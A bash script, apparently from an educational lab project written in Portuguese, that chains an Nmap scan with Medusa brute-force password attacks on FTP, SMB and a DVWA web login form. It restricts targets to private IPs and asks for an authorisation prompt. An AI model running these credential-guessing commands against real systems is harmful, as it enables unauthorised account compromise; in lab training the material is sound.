#!/usr/bin/env bash
# Script de apoio para auditoria controlada (Nmap + Medusa) em laboratorio isolado.
# Uso: ./scripts/lab_bruteforce_audit.sh <IP_PRIVADO_DO_ALVO>

set -euo pipefail

if [[ $# -ne 1 ]]; then
  echo "Uso: $0 <IP_PRIVADO_DO_ALVO>"
  echo "Exemplo: $0 192.168.56.101"
  exit 1
fi

TARGET_IP="$1"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_ROOT="$(cd "${SCRIPT_DIR}/.." && pwd)"
USERS_FILE="${PROJECT_ROOT}/wordlists/users.txt"
PASS_FILE="${PROJECT_ROOT}/wordlists/passwords.txt"
RESULTS_DIR="${PROJECT_ROOT}/results"

# Valida se o alvo pertence a uma faixa privada RFC1918 (uso restrito a laboratorio)
is_private_ip() {
  local ip="$1"
  if [[ "$ip" =~ ^10\.([0-9]{1,3}\.){2}[0-9]{1,3}$ ]] || \
     [[ "$ip" =~ ^192\.168\.[0-9]{1,3}\.[0-9]{1,3}$ ]] || \
     [[ "$ip" =~ ^172\.(1[6-9]|2[0-9]|3[0-1])\.[0-9]{1,3}\.[0-9]{1,3}$ ]]; then
    IFS='.' read -r o1 o2 o3 o4 <<< "$ip"
    for oct in "$o1" "$o2" "$o3" "$o4"; do
      if (( oct < 0 || oct > 255 )); then
        return 1
      fi
    done
    return 0
  fi
  return 1
}

if ! is_private_ip "$TARGET_IP"; then
  echo "ERRO: '$TARGET_IP' nao e um IP privado valido (RFC1918)."
  echo "Este script aceita apenas redes de laboratorio isoladas (10.x.x.x, 172.16-31.x.x, 192.168.x.x)."
  exit 1
fi

for cmd in nmap medusa; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERRO: ferramenta '$cmd' nao encontrada no PATH. Execute no Kali Linux."
    exit 1
  fi
done

if [[ ! -f "$USERS_FILE" || ! -f "$PASS_FILE" ]]; then
  echo "ERRO: wordlists nao encontradas em ${PROJECT_ROOT}/wordlists/."
  exit 1
fi

echo "============================================================"
echo " AUDITORIA CONTROLADA EM LABORATORIO (USO EDUCACIONAL)"
echo " Alvo: ${TARGET_IP}"
echo " Wordlist usuarios: ${USERS_FILE}"
echo " Wordlist senhas:   ${PASS_FILE}"
echo "============================================================"
read -r -p "Confirma que ${TARGET_IP} e uma VM propria e autorizada? (s/N): " CONFIRM
if [[ "${CONFIRM}" != "s" && "${CONFIRM}" != "S" ]]; then
  echo "Execucao cancelada."
  exit 0
fi

mkdir -p "$RESULTS_DIR"

echo ""
echo "[1/3] Executando varredura Nmap nas portas 21, 80 e 445..."
nmap -sV -sC -p 21,80,445 "$TARGET_IP" -oN "${RESULTS_DIR}/01-nmap-scan.txt"

echo ""
echo "[2/3] Testando servico FTP (porta 21) com Medusa..."
medusa -h "$TARGET_IP" -U "$USERS_FILE" -P "$PASS_FILE" -M ftp -t 4 -f -v 4 -O "${RESULTS_DIR}/02-medusa-ftp.txt" || true

echo ""
echo "[3/3] Testando servico SMB (porta 445) com Medusa..."
medusa -h "$TARGET_IP" -U "$USERS_FILE" -P "$PASS_FILE" -M smbnt -t 4 -f -v 4 -O "${RESULTS_DIR}/04-medusa-smb.txt" || true

echo ""
echo "============================================================"
echo " Testes FTP e SMB finalizados. Logs salvos em: ${RESULTS_DIR}"
echo " Para o teste Web (porta 80), ajuste endpoint/cookie do DVWA:"
echo "   medusa -h ${TARGET_IP} -U wordlists/users.txt -P wordlists/passwords.txt \\"
echo "     -M web-form -m FORM:"dvwa/vulnerabilities/brute/" \\"
echo "     -m DENY-SIGNAL:"Username and/or password incorrect." \\"
echo "     -m FORM-DATA:"get?username=^USER^&password=^PASS^&Login=Login" \\"
echo "     -t 4 -f -v 4 -O results/03-medusa-web.txt"
echo " Consulte os parametros na sua versao com: medusa -M web-form -q"
echo "============================================================"
